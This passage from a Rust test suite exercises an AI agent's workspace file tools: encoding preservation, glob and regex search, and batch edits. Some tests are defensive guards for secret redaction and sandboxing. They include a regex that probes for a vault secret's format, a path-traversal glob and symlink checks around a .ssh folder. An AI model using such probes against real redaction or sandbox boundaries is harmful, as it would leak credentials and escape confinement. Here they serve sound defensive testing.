        let ws = temp_ws("bom-preserve");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let agent_dir = ws.join("helios");
        fs::create_dir_all(&agent_dir).expect("agent dir");

        // 1. Existing UTF-8 BOM + LF file overwritten with plain LF content must keep BOM + LF.
        fs::write(
            agent_dir.join("bom_lf.txt"),
            "\u{feff}alpha = 1\nbeta = 2\n".as_bytes(),
        )
        .expect("seed bom_lf");
        let (ok_lf, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "bom_lf.txt",
                "content": "alpha = 10\nbeta = 20\n",
                "overwrite": true
            }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_lf);
        let disk_lf = fs::read(agent_dir.join("bom_lf.txt")).expect("read bom_lf");
        assert_eq!(disk_lf, "\u{feff}alpha = 10\nbeta = 20\n".as_bytes());

        // 2. Existing UTF-8 BOM + CRLF file overwritten with explicit CRLF content must keep BOM + CRLF without doubling \r.
        fs::write(
            agent_dir.join("bom_crlf.txt"),
            "\u{feff}one = 1\r\ntwo = 2\r\n".as_bytes(),
        )
        .expect("seed bom_crlf");
        let (ok_crlf, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "bom_crlf.txt",
                "content": "one = 10\r\ntwo = 20\r\n",
                "overwrite": true
            }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_crlf);
        let disk_crlf = fs::read(agent_dir.join("bom_crlf.txt")).expect("read bom_crlf");
        assert_eq!(disk_crlf, "\u{feff}one = 10\r\ntwo = 20\r\n".as_bytes());

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn edit_file_rejects_redacted_placeholder_in_old_text_before_not_found_loop() {
        let ws = temp_ws("redacted-old");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let secrets = vec![ResolvedVaultSecret {
            scope: crate::vault::VaultScope::Agent("helios".into()),
            name: "STRIPE_KEY".into(),
            label: "Stripe Key".into(),
            value: "sk_live_real_secret_value".into(),
            target_path: None,
        }];
        let redactor = VaultRedactor::new(&secrets);

        let (ok_seed, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "config.toml",
                "content": "[auth]\napi_key = \"sk_live_real_secret_value\"\nretries = 2\n"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_seed);

        // Model copied surrounding context from `read_file` including `[REDACTED:STRIPE_KEY]` into `old_text`.
        let (ok_edit, res) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "config.toml",
                "old_text": "api_key = \"[REDACTED:STRIPE_KEY]\"\nretries = 2",
                "new_text": "api_key = \"[REDACTED:STRIPE_KEY]\"\nretries = 5"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_edit);
        assert_eq!(res["error"], json!("redacted_placeholder_forbidden"));
        assert_eq!(res["edit_index"], json!(1));
        assert_eq!(res["placeholder"], json!("[REDACTED:STRIPE_KEY]"));
        let detail = res["detail"].as_str().expect("detail");
        assert!(
            detail.contains("old_text") && detail.contains("exclude redacted lines"),
            "unexpected detail: {detail}"
        );

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn search_and_list_skip_noisy_dirs_unless_scoped_and_flag_scan_cap_truncation() {
        let ws = temp_ws("noisy-and-cap");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let agent_dir = ws.join("helios");

        for (rel_file, body) in [
            ("node_modules/pkg/index.js", "const needle_xyz = 1;\n"),
            ("node_modules/pkg/dist/bundle.js", "const needle_xyz = 2;\n"),
            (".venv/lib/site.py", "needle_xyz = 3\n"),
            ("target/debug/gen.rs", "const needle_xyz: i32 = 4;\n"),
            ("__pycache__/mod.pyc.txt", "needle_xyz = 5\n"),
            ("src/lib.rs", "pub const NEEDLE_XYZ: usize = 42;\n"),
        ] {
            let full = agent_dir.join(rel_file);
            fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
            fs::write(full, body).expect("write");
        }

        // 1. Root `search_files` skips noisy dirs and finds only `src/lib.rs`.
        let (ok_s, s_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "needle_xyz" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_s);
        let hit_paths: Vec<&str> = s_res["matches"]
            .as_array()
            .expect("matches")
            .iter()
            .filter_map(|m| m["path"].as_str())
            .collect();
        assert_eq!(hit_paths, vec!["src/lib.rs"]);
        assert_eq!(s_res["truncated"], json!(false));

        // 2. Explicit `path: "node_modules"` opts in (including nested `dist/bundle.js`).
        let (ok_nm, nm_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "needle_xyz", "path": "node_modules" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_nm);
        let nm_paths: Vec<&str> = nm_res["matches"]
            .as_array()
            .expect("nm matches")
            .iter()
            .filter_map(|m| m["path"].as_str())
            .collect();
        assert_eq!(
            nm_paths,
            vec![
                "node_modules/pkg/dist/bundle.js",
                "node_modules/pkg/index.js"
            ]
        );

        // 3. Recursive `list_files` at root shows top-level `node_modules` / `.venv` / `target` dir entries
        //    without descending into their children, while descending into `src/lib.rs`.
        let (ok_l, l_res) = execute_workspace_tool(
            LIST_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "recursive": true, "max_depth": 5 }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_l);
        let listed: Vec<&str> = l_res["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .filter_map(|e| e["path"].as_str())
            .collect();
        assert!(listed.contains(&"node_modules"));
        assert!(listed.contains(&".venv"));
        assert!(listed.contains(&"target"));
        assert!(listed.contains(&"src/lib.rs"));
        assert!(!listed.contains(&"node_modules/pkg"));
        assert!(!listed.contains(&".venv/lib"));
        assert!(!listed.contains(&"target/debug"));

        // Explicit `path: "node_modules"` with `recursive: true` lists inside `node_modules`.
        let (ok_lnm, lnm_res) = execute_workspace_tool(
            LIST_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "path": "node_modules", "recursive": true, "max_depth": 5 }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_lnm);
        let listed_nm: Vec<&str> = lnm_res["entries"]
            .as_array()
            .expect("nm entries")
            .iter()
            .filter_map(|e| e["path"].as_str())
            .collect();
        assert!(listed_nm.contains(&"node_modules/pkg/dist/bundle.js"));

        // 4. Exceeding `SEARCH_MAX_SCANNED_FILES` (2,000) sets `truncated: true` even with 0 matches!
        let bulk_dir = agent_dir.join("corpus");
        fs::create_dir_all(&bulk_dir).expect("corpus");
        for i in 0..(SEARCH_MAX_SCANNED_FILES + 5) {
            fs::write(bulk_dir.join(format!("f_{i:04}.txt")), "hello\n").expect("seed bulk");
        }
        let (ok_cap, cap_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "never_present_token", "path": "corpus" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_cap);
        assert_eq!(cap_res["matches"], json!([]));
        assert_eq!(
            cap_res["truncated"],
            json!(true),
            "exceeding SEARCH_MAX_SCANNED_FILES must report truncated: true"
        );

        let _ = fs::remove_dir_all(&ws);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_list_dir_reads_0700_dirs_without_chmod_and_rejects_symlinks() {
        use std::os::unix::fs::{PermissionsExt, symlink};

        let ws = temp_ws("strict-0700");
        let agent_dir = ws.join("helios");
        let ssh_dir = agent_dir.join(".ssh");
        fs::create_dir_all(&ssh_dir).expect("mkdir .ssh");
        fs::write(ssh_dir.join("config"), "Host prod\n  User krew\n").expect("write config");
        fs::set_permissions(&ssh_dir, fs::Permissions::from_mode(0o700)).expect("chmod 0700");
        fs::set_permissions(ssh_dir.join("config"), fs::Permissions::from_mode(0o600))
            .expect("chmod 0600");

        let root_rel = WorkspaceRelPath::parse("").expect("root rel");
        let (listed, truncated) =
            collect_list_entries_via_sandbox(&agent_dir, &root_rel, 4, true, true, None)
                .await
                .expect("sandbox list");
        assert!(!truncated);
        let paths: Vec<&str> = listed.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, vec![".ssh", ".ssh/config"]);

        let (search_rels, cap_hit) = collect_searchable_files_via_sandbox(
            &agent_dir,
            &root_rel,
            true,
            &BTreeSet::new(),
            None,
            None,
        )
        .await
        .expect("sandbox search walk");
        assert!(!cap_hit);
        assert_eq!(
            search_rels.iter().map(|r| r.as_str()).collect::<Vec<_>>(),
            vec![".ssh/config"]
        );

        // Verify `.ssh` remained strictly `0700` and `.ssh/config` remained `0600`.
        let ssh_mode = fs::symlink_metadata(&ssh_dir)
            .expect("stat .ssh")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(ssh_mode, 0o700, ".ssh mode must never be broadened");
        let cfg_mode = fs::symlink_metadata(ssh_dir.join("config"))
            .expect("stat config")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(cfg_mode, 0o600, ".ssh/config mode must never be broadened");

        // Symlink ancestor must be rejected with `InvalidPath`.
        symlink(&ssh_dir, agent_dir.join("link_ssh")).expect("symlink");
        let sym_rel = WorkspaceRelPath::parse("link_ssh").expect("sym rel");
        let err = collect_list_entries_via_sandbox(&agent_dir, &sym_rel, 2, true, true, None)
            .await
            .expect_err("symlink dir must fail");
        assert!(matches!(err, WorkspaceOpError::InvalidPath(_)));

        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn search_files_openai_schema_exposes_glob_and_regex() {
        let wire = workspace_tools_openai_wire();
        let search_def = wire
            .iter()
            .find(|t| t["function"]["name"] == json!(SEARCH_FILES_TOOL_NAME))
            .expect("search_files tool definition");
        let props = &search_def["function"]["parameters"]["properties"];
        assert_eq!(props["glob"]["type"], json!("string"));
        assert_eq!(props["regex"]["type"], json!("boolean"));
        assert_eq!(
            search_def["function"]["parameters"]["required"],
            json!(["query"])
        );
        assert_eq!(
            search_def["function"]["parameters"]["additionalProperties"],
            json!(false)
        );
    }

    #[tokio::test]
    async fn search_files_glob_filters_basename_nested_braces_single_file_and_scan_cap() {
        let ws = temp_ws("search-glob");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let agent_dir = ws.join("helios");

        for (rel_file, body) in [
            ("Cargo.toml", "[package]\nname = \"alpha_marker\"\n"),
            (
                "crates/app/Cargo.toml",
                "[package]\nname = \"alpha_marker\"\n",
            ),
            ("src/lib.rs", "pub fn alpha_marker() {}\n"),
            ("src/nested/engine.rs", "pub fn alpha_marker_nested() {}\n"),
            ("docs/guide.md", "# alpha_marker guide\n"),
            (
                ".agents/skills/review/SKILL.md",
                "---\nname: review\ndescription: Review code\n---\nCheck alpha_marker.\n",
            ),
            ("node_modules/pkg/index.js", "const alpha_marker = 1;\n"),
        ] {
            let full = agent_dir.join(rel_file);
            fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
            fs::write(full, body).expect("write");
        }

        // Seed > SEARCH_MAX_SCANNED_FILES `.json` files plus 1 `.rs` file in `corpus/`.
        let corpus_dir = agent_dir.join("corpus");
        fs::create_dir_all(&corpus_dir).expect("corpus dir");
        for i in 0..(SEARCH_MAX_SCANNED_FILES + 5) {
            fs::write(
                corpus_dir.join(format!("a_{i:04}.json")),
                "{\"k\": \"alpha_marker\"}\n",
            )
            .expect("write json");
        }
        fs::write(
            corpus_dir.join("z_needle.rs"),
            "fn alpha_marker_last() {}\n",
        )
        .expect("write rs");

        // 1. Basename glob `*.rs` matches `.rs` files at any depth and filters BEFORE `SEARCH_MAX_SCANNED_FILES`.
        let (ok_rs, rs_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "glob": "*.rs" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_rs, "glob *.rs failed: {rs_res}");
        let rs_paths: Vec<&str> = rs_res["matches"]
            .as_array()
            .expect("matches")
            .iter()
            .filter_map(|m| m["path"].as_str())
            .collect();
        assert_eq!(
            rs_paths,
            vec!["corpus/z_needle.rs", "src/lib.rs", "src/nested/engine.rs"]
        );
        assert_eq!(
            rs_res["truncated"],
            json!(false),
            "glob filtering before scan cap must prevent false truncation across non-matching files"
        );

        // 2. Root-anchored glob `/*.toml` (and `./*.toml`) matches only root `Cargo.toml`.
        for root_glob in ["/*.toml", "./*.toml"] {
            let (ok_root, root_res) = execute_workspace_tool(
                SEARCH_FILES_TOOL_NAME,
                &cfg,
                "helios",
                &json!({ "query": "alpha_marker", "glob": root_glob }),
                &[],
                &VaultRedactor::default(),
            )
            .await;
            assert!(ok_root, "{root_glob} failed: {root_res}");
            let root_paths: Vec<&str> = root_res["matches"]
                .as_array()
                .expect("matches")
                .iter()
                .filter_map(|m| m["path"].as_str())
                .collect();
            assert_eq!(root_paths, vec!["Cargo.toml"], "glob={root_glob}");
        }

        // 3. Nested globstar `src/**/*.rs` matches both `src/lib.rs` and `src/nested/engine.rs`.
        let (ok_sub, sub_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "glob": "src/**/*.rs" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_sub);
        let sub_paths: Vec<&str> = sub_res["matches"]
            .as_array()
            .expect("matches")
            .iter()
            .filter_map(|m| m["path"].as_str())
            .collect();
        assert_eq!(sub_paths, vec!["src/lib.rs", "src/nested/engine.rs"]);

        // 4. Brace alternation `*.{toml,md}` matches `.toml` and `.md` (including `.agents/skills/...`).
        let (ok_brace, brace_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "glob": "*.{toml,md}" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_brace);
        let brace_paths: Vec<&str> = brace_res["matches"]
            .as_array()
            .expect("matches")
            .iter()
            .filter_map(|m| m["path"].as_str())
            .collect();
        assert_eq!(
            brace_paths,
            vec![
                ".agents/skills/review/SKILL.md",
                "Cargo.toml",
                "crates/app/Cargo.toml",
                "docs/guide.md",
            ]
        );

        // 5. Single-file `path` + `glob` mismatch returns empty matches; matching `glob` returns hit.
        let (ok_sf_miss, sf_miss) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "path": "src/lib.rs", "glob": "*.md" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_sf_miss);
        assert_eq!(sf_miss["matches"], json!([]));
        assert_eq!(sf_miss["truncated"], json!(false));

        let (ok_sf_hit, sf_hit) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "path": "src/lib.rs", "glob": "*.rs" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_sf_hit);
        assert_eq!(sf_hit["matches"].as_array().expect("matches").len(), 1);

        // 6. `glob: "*.js"` still skips `node_modules`, whereas `glob: "node_modules/**/*.js"` opts in.
        let (ok_js_skip, js_skip) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "glob": "*.js" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_js_skip);
        assert_eq!(js_skip["matches"], json!([]));

        let (ok_js_opt, js_opt) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "alpha_marker", "glob": "node_modules/**/*.js" }),
            &[],
            &VaultRedactor::default(),
        )
        .await;
        assert!(ok_js_opt);
        assert_eq!(
            js_opt["matches"][0]["path"],
            json!("node_modules/pkg/index.js")
        );

        // 7. Invalid glob patterns fail fast with `invalid_arguments`.
        for bad_glob in [
            json!("[unclosed"),
            json!("{a,b"),
            json!("a}b"),
            json!("../escape/*.rs"),
            json!(42),
        ] {
            let (ok_bad, bad_res) = execute_workspace_tool(
                SEARCH_FILES_TOOL_NAME,
                &cfg,
                "helios",
                &json!({ "query": "alpha_marker", "glob": bad_glob }),
                &[],
                &VaultRedactor::default(),
            )
            .await;
            assert!(!ok_bad, "expected invalid glob failure for {bad_glob}");
            assert_eq!(bad_res["error"], json!("invalid_arguments"));
        }

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn search_files_regex_matches_patterns_validates_syntax_and_blocks_vault_secret_oracle() {
        let ws = temp_ws("search-regex");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let secrets = vec![
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "PROD_KEY".into(),
                label: "Prod Key".into(),
                value: "sk-live-secret-token-98765".into(),
                target_path: None,
            },
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "TLS_KEY".into(),
                label: "TLS Key".into(),
                value: "pem-bytes".into(),
                target_path: Some(".secrets/tls.key".into()),
            },
        ];
        let redactor = VaultRedactor::new(&secrets);

        let agent_dir = ws.join("helios");
        fs::create_dir_all(agent_dir.join("src")).expect("src");
        fs::create_dir_all(agent_dir.join("docs")).expect("docs");
        fs::create_dir_all(agent_dir.join(".secrets")).expect(".secrets");
        fs::write(
            agent_dir.join("src/auth.rs"),
            concat!(
                "pub async fn verify_session(id: &str) -> bool {\n",
                "    let literal_meta = \"fn (foo|bar)\";\n",
                "    let key = \"sk-live-secret-token-98765\";\n",
                "    const WARN_CODE: &str = \"ERR_401\";\n",
                "    !id.is_empty()\n",
                "}\n",
            ),
        )
        .expect("write auth.rs");
        fs::write(
            agent_dir.join("docs/notes.md"),
            "pub async fn verify_docs() in markdown\n",
        )
        .expect("write notes.md");
        fs::write(agent_dir.join(".secrets/tls.key"), "pem-bytes\n").expect("write secret file");

        // 1. Default (`regex` omitted / false) treats regex metacharacters literally.
        let (ok_lit, lit_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "fn (foo|bar)" }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_lit);
        assert_eq!(lit_res["matches"].as_array().expect("matches").len(), 1);
        assert_eq!(lit_res["matches"][0]["line"], json!(2));

        // 2. `regex: true` + `glob: "*.rs"` matches Rust signature and excludes `.md`.
        let (ok_re, re_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": r"^pub\s+async\s+fn\s+verify_\w+\(",
                "regex": true,
                "glob": "*.rs"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_re, "regex search failed: {re_res}");
        let re_matches = re_res["matches"].as_array().expect("matches");
        assert_eq!(re_matches.len(), 1);
        assert_eq!(re_matches[0]["path"], json!("src/auth.rs"));
        assert_eq!(re_matches[0]["line"], json!(1));

        // 3. `case_sensitive: true` with `regex: true` respects character case.
        let (ok_cs_miss, cs_miss) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": r"err_\d{3}",
                "regex": true,
                "case_sensitive": true
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_cs_miss);
        assert_eq!(cs_miss["matches"], json!([]));

        let (ok_cs_hit, cs_hit) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": r"ERR_\d{3}",
                "regex": true,
                "case_sensitive": true
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_cs_hit);
        assert_eq!(cs_hit["matches"].as_array().expect("matches").len(), 1);
        assert_eq!(cs_hit["matches"][0]["line"], json!(4));

        // 4. Anti-oracle invariant: regex matching the raw Vault secret format MUST NOT match!
        let (ok_oracle, oracle_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": r"sk-live-[a-z]+-token-\d+",
                "regex": true
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_oracle);
        assert_eq!(
            oracle_res["matches"],
            json!([]),
            "VaultRedactor must scrub before regex matching to prevent secret-probing oracle"
        );

        // Protected `secret_paths` remain non-searchable even when `glob` does not match.
        let (ok_sec_path, sec_path_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": "pem",
                "path": ".secrets/tls.key",
                "glob": "*.txt"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_sec_path);
        assert_eq!(sec_path_res["error"], json!("secret_file_protected"));

        // 5. Invalid regex syntax and non-boolean `regex` fail fast with `invalid_arguments`.
        let (ok_bad_re, bad_re_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": "(unclosed[class",
                "regex": true
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_bad_re);
        assert_eq!(bad_re_res["error"], json!("invalid_arguments"));

        let (ok_bad_type, bad_type_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "query": "verify",
                "regex": "true"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_bad_type);
        assert_eq!(bad_type_res["error"], json!("invalid_arguments"));

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn edit_file_batch_schema_and_argument_guards() {
        let tools = workspace_tools_openai_wire();
        assert_eq!(
            tools.len(),
            6,
            "workspace tool catalog must remain at 6 tools"
        );
        let edit_tool = tools
            .iter()
            .find(|t| t["function"]["name"] == json!(EDIT_FILE_TOOL_NAME))
            .expect("edit_file tool schema");
        assert_eq!(edit_tool["function"]["parameters"]["required"], json!([]));
        assert!(
            edit_tool["function"]["parameters"]["properties"]["files"].is_object(),
            "edit_file schema must expose `files` batch array"
        );
        assert!(
            WORKSPACE_TOOLS_SYSTEM_HINT.contains("files"),
            "system hint should mention transactional multi-file `files` mode"
        );

        let ws = temp_ws("batch-guards");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let redactor = VaultRedactor::default();

        // 1. Mixing top-level `path` and `files` is rejected.
        let (ok, res) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "a.txt",
                "old_text": "x",
                "new_text": "y",
                "files": [{ "path": "b.txt", "content": "hi\n" }]
            }),
            &[],
            &redactor,
        )
        .await;
        assert!(!ok);
        assert_eq!(res["error"], json!("invalid_arguments"));

        // 2. Empty `files: []` and `> 20` entries are rejected.
        let (ok_empty, res_empty) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "files": [] }),
            &[],
            &redactor,
        )
        .await;
        assert!(!ok_empty);
        assert_eq!(res_empty["error"], json!("invalid_arguments"));

        let too_many: Vec<Value> = (0..21)
            .map(|i| json!({ "path": format!("f{i}.txt"), "content": "x\n" }))
            .collect();
        let (ok_many, res_many) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "files": too_many }),
            &[],
            &redactor,
        )
        .await;
        assert!(!ok_many);
        assert_eq!(res_many["error"], json!("invalid_arguments"));

        // 3. Mixing `content` + `old_text` inside a single `files[]` item is rejected.
        let (ok_mix, res_mix) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "files": [{
                    "path": "a.txt",
                    "content": "full\n",
                    "old_text": "a",
                    "new_text": "b"
                }]
            }),
            &[],
            &redactor,
        )
        .await;
        assert!(!ok_mix);
        assert_eq!(res_mix["error"], json!("invalid_arguments"));
        assert_eq!(res_mix["file_index"], json!(1));

        // 4. Duplicate normalized paths (`./src/a.ts` vs `/workspace/helios/src/a.ts`) are rejected.
        let (ok_dup, res_dup) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "files": [
                    { "path": "./src/a.ts", "content": "export const a = 1;\n" },
                    { "path": "/workspace/helios/src/a.ts", "content": "export const a = 2;\n", "overwrite": true }
                ]
            }),
            &[],
            &redactor,
        )
        .await;
        assert!(!ok_dup);
        assert_eq!(res_dup["error"], json!("duplicate_file_path"));
        assert_eq!(res_dup["file_index"], json!(2));
        assert_eq!(res_dup["first_file_index"], json!(1));
        assert_eq!(res_dup["path"], json!("src/a.ts"));

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn edit_file_batch_mixed_write_and_3tier_edit_preserves_crlf_and_compact_response() {
        let ws = temp_ws("batch-mixed");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws).with_lsp_enabled(false);
        let redactor = VaultRedactor::default();

        // Seed CRLF `src/billing.ts` (with trailing spaces on line 2) and 4-space indented `src/checkout.ts`.
        let (_, b_seed) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "src/billing.ts",
                "content": "export function oldCalc(x: number): number {   \r\n  return x * 2;\r\n}\r\n"
            }),
            &[],
            &redactor,
        )
        .await;
        let billing_rev = b_seed["rev"].as_str().expect("billing rev").to_string();

        let (_, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "src/checkout.ts",
                "content": "import { oldCalc } from './billing';\n\nexport class Cart {\n    run(n: number): number {\n        return oldCalc(n);\n    }\n}\n"
            }),
            &[],
            &redactor,
        )
        .await;

        // Atomic 3-file transaction: create `src/types.ts` + Tier 2 CRLF edit `src/billing.ts` + multi-hunk (exact + Tier 3 reindented) `src/checkout.ts`.
        let (ok, batch_res) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "files": [
                    {
                        "path": "src/types.ts",
                        "content": "export type Amount = number;\n"
                    },
                    {
                        "path": "src/billing.ts",
                        "expected_rev": billing_rev,
                        "old_text": "export function oldCalc(x: number): number {\n",
                        "new_text": "import type { Amount } from './types';\nexport function computeInvoice(x: Amount): Amount {\n"
                    },
                    {
                        "path": "src/checkout.ts",
                        "edits": [
                            {
                                "old_text": "import { oldCalc } from './billing';",
                                "new_text": "import { computeInvoice } from './billing';"
                            },
                            {
                                "old_text": "run(n: number): number {\n    return oldCalc(n);\n}",
                                "new_text": "run(n: number): number {\n    return computeInvoice(n);\n}"
                            }
                        ]
                    }
                ]
            }),
            &[],
            &redactor,
        )
        .await;
        assert!(ok, "batch edit_file failed: {batch_res}");
        assert_eq!(batch_res["mutated"], json!(true));
        assert_eq!(batch_res["files_mutated"], json!(3));
        assert!(batch_res.get("diagnostics_files").is_none());

        let results = batch_res["results"].as_array().expect("results array");
        assert_eq!(results.len(), 3);
        for item in results {
            assert!(
                item.get("snippet").is_none(),
                "compact batch mode must omit verbose snippets: {item}"
            );
        }
        assert_eq!(results[0]["path"], json!("src/types.ts"));
        assert_eq!(results[0]["mode"], json!("write"));
        assert_eq!(results[0]["overwritten"], json!(false));
        assert_eq!(results[0]["total_lines"], json!(1));

        assert_eq!(results[1]["path"], json!("src/billing.ts"));
        assert_eq!(results[1]["mode"], json!("edit"));
        assert_eq!(results[1]["edits_applied"], json!(1));
        assert_eq!(results[1]["match_tiers"], json!(["trimmed_trailing"]));

        assert_eq!(results[2]["path"], json!("src/checkout.ts"));
        assert_eq!(results[2]["mode"], json!("edit"));
        assert_eq!(results[2]["edits_applied"], json!(2));
        assert_eq!(results[2]["match_tiers"], json!(["exact", "reindented"]));

        // Verify CRLF was preserved on `src/billing.ts` and Tier 3 indentation (+4 spaces) applied on `src/checkout.ts`.
        let (ok_read, read_billing) = execute_workspace_tool(
            READ_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "path": "src/billing.ts" }),
            &[],
            &redactor,
        )
        .await;
        assert!(ok_read);
        assert_eq!(read_billing["line_ending"], json!("crlf"));

        let checkout_disk =
            fs::read_to_string(ws.join("helios/src/checkout.ts")).expect("read checkout");
        assert!(
            checkout_disk
                .contains("    run(n: number): number {\n        return computeInvoice(n);\n    }"),
            "Tier 3 reindentation must preserve 4-space shift: {checkout_disk}"
        );

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn edit_file_batch_preflight_rolls_back_all_in_ram_when_any_entry_fails() {
        let ws = temp_ws("batch-preflight");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws).with_lsp_enabled(false);
        let secrets = vec![
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "API_TOKEN".into(),
                label: "API Token".into(),
                value: "sk-preflight-secret-9999".into(),
                target_path: None,
            },
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "CERT_KEY".into(),
                label: "Cert Key".into(),
                value: "pem-data".into(),
                target_path: Some(".secrets/cert.pem".into()),
            },
        ];
        let redactor = VaultRedactor::new(&secrets);

        let orig_content = "alpha = 1\nbeta = 2\ntoken = \"sk-preflight-secret-9999\"\n";
        let (_, seed_res) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "path": "src/existing.py", "content": orig_content }),
            &secrets,
            &redactor,
        )
        .await;
        let orig_rev = seed_res["rev"].as_str().expect("rev").to_string();

        let (_, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
